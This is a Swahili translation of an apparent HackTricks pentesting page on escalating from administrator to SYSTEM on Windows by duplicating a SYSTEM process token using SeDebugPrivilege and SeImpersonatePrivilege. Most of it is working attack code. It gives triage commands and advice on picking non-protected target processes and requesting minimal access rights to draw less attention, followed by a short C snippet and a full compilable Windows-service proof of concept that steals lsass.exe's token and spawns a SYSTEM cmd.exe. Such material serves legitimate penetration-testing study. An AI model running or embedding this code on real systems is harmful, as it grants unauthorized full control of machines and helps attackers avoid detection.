# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - Nakili Tokeni

{{#include ../../banners/hacktricks-training.md}}

Ukurasa huu unaeleza toleo la **kuiba tokeni mwenyewe** , ambapo muktadha wa **Uadilifu wa Juu** ambao tayari una **`SeDebugPrivilege`** na **`SeImpersonatePrivilege`** hufungua mchakato unaofaa wa **SYSTEM** , **hunakili tokeni yake**, na **huanzisha mchakato mpya** kwa kutumia tokeni hiyo.

Ikiwa unahitaji tu ganda la haraka la `SYSTEM` kutoka kwa mchakato wa msimamizi wenye mapendeleo, angalia pia:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Ikiwa **huna** njia ya kushughulikia mchakato lakini una **`SeImpersonatePrivilege`**, njia ya **bomba lenye jina / Potato** kwa kawaida ni rahisi zaidi:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Tathmini ya haraka

Kabla ya kujaribu njia ya kunakili tokeni, hakikisha kwamba mchakato wa sasa tayari uko katika muktadha unaofaa:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** ndiyo inayokuwezesha kufungua michakato mingi ya SYSTEM **isiyolindwa** , hata wakati DACL yake kwa kawaida ingekuzuia.
- **`SeImpersonatePrivilege`** ndiyo inayofanya **`CreateProcessWithTokenW`** iwezekane kutumika baadaye.
- Ikiwa njia ya kunakili tokeni inakupa tu tokeni dhaifu au iliyochujwa ya SYSTEM, iibe kutoka kwa **mchakato mwingine wa SYSTEM**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Chagua mchakato lengwa kwa uangalifu

Mbinu hii mara nyingi huonyeshwa ikitumika dhidi ya **`lsass.exe`**, lakini katika Windows za kisasa mara nyingi huo ndio **mlengwa asiye sahihi**:

- Ikiwa **Ulinzi wa LSA / RunAsPPL** umewashwa, **`lsass.exe`** hulindwa na mchakato wa kawaida wa msimamizi wenye `SeDebugPrivilege` bado hautaweza kuufungua.<sup>[[2]](#references)</sup>
- Pendelea **michakato ya SYSTEM isiyo ya PPL** , kama vile **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`**, au mfano wa mapema wa **`svchost.exe`** .
- **Michakato iliyolindwa** na baadhi ya michakato maalum kama vile **`System`** au **`csrss.exe`** si malengo halisi ya kiwango cha user-mode kwa mbinu hii.
- Tumia **Process Hacker / Process Explorer** ikiwa imeendeshwa kwa mapendeleo ya juu ili kuthibitisha kwamba tokeni lengwa ina mapendeleo unayotaka kabla ya kuinakili.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>Maelezo ya API muhimu kwa vitendo

PoC nyingi za umma huomba **`PROCESS_ALL_ACCESS`** na **`TOKEN_ALL_ACCESS`**, lakini hilo huvutia umakini zaidi ya inavyohitajika. Kwa vitendo:

- Fungua mchakato lengwa kwa kutumia haki zinazohitajika tu (kwa kawaida **`PROCESS_QUERY_INFORMATION`** au **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Fungua tokeni kwa kutumia haki zinazohitajika ili kuunda mchakato: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Tumia **`DuplicateTokenEx(..., TokenPrimary, ...)`** kuunda **tokeni msingi**; tokeni ya kuiga mtumiaji pekee haitoshi kuunda mchakato mpya.
- Ikiwa **`CreateProcessWithTokenW`** itashindwa kwa **`1314`**, badili utumie **`CreateProcessAsUserW`**.
- Ukizindua kutoka kwa **huduma / Kikao cha 0**, kumbuka kwamba **`CreateProcessWithTokenW`** humweka mchakato mtoto katika **kikao cha mpigaji**. Ikiwa unahitaji ganda la eneo-kazi linaloonekana, tumia **`CreateProcessAsUserW`** na uhamishe tokeni hadi kipindi unachotaka.<sup>[[1]](#references)</sup>

Mtiririko wa chini kabisa wa kisasa unaonekana hivi:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>Uthibitisho wa dhana wa huduma kamili

Msimbo ufuatao **hutumia vibaya haki za `SeDebugPrivilege` na `SeImpersonatePrivilege`** kunakili tokeni kutoka kwa **mchakato unaoendeshwa kama SYSTEM** na wenye **haki zote za tokeni**. Katika hali hii, msimbo unaweza kukompailiwa na kutumiwa kama **jozi ya faili ya huduma ya Windows** ili kuthibitisha kuwa mbinu hiyo inafanya kazi.<sup>[[3]](#references)</sup>

Sehemu kuu ya **msimbo ambapo upandishaji wa haki hutokea** iko ndani ya chaguo la kukokotoa **`Exploit`** . Ndani ya chaguo hilo la kukokotoa unaweza kuona kuwa **`lsass.exe`** inatafutwa, **tokeni yake inanakiliwa**, na hatimaye tokeni hiyo inatumiwa kuanzisha **`cmd.exe`** mpya yenye haki zote za tokeni iliyonakiliwa.

Kwenye mifumo ya kisasa, mara nyingi utataka kubadilisha **`lsass.exe`** na **mchakato mwingine wa SYSTEM usio wa PPL** kama vile **`winlogon.exe`**, **`wininit.exe`**, au **`services.exe`**.

Michakato mingine inayoendeshwa kama SYSTEM yenye haki zote au nyingi za tokeni ni: **`services.exe`**, **`svchost.exe`** (baadhi ya michakato ya kwanza), **`wininit.exe`**, **`csrss.exe`**... Kumbuka kwamba kwa ujumla **hutaweza kunakili tokeni kutoka kwa mchakato uliolindwa**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Chaguo la kukokotoa CreateProcessWithTokenW (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Sanidi ulinzi wa ziada wa LSA (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Kuendesha programu yangu kama huduma (cboard.cprogramming.com) – Kiunzi cha huduma ya Windows kilichotumiwa na uthibitisho wa dhana](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
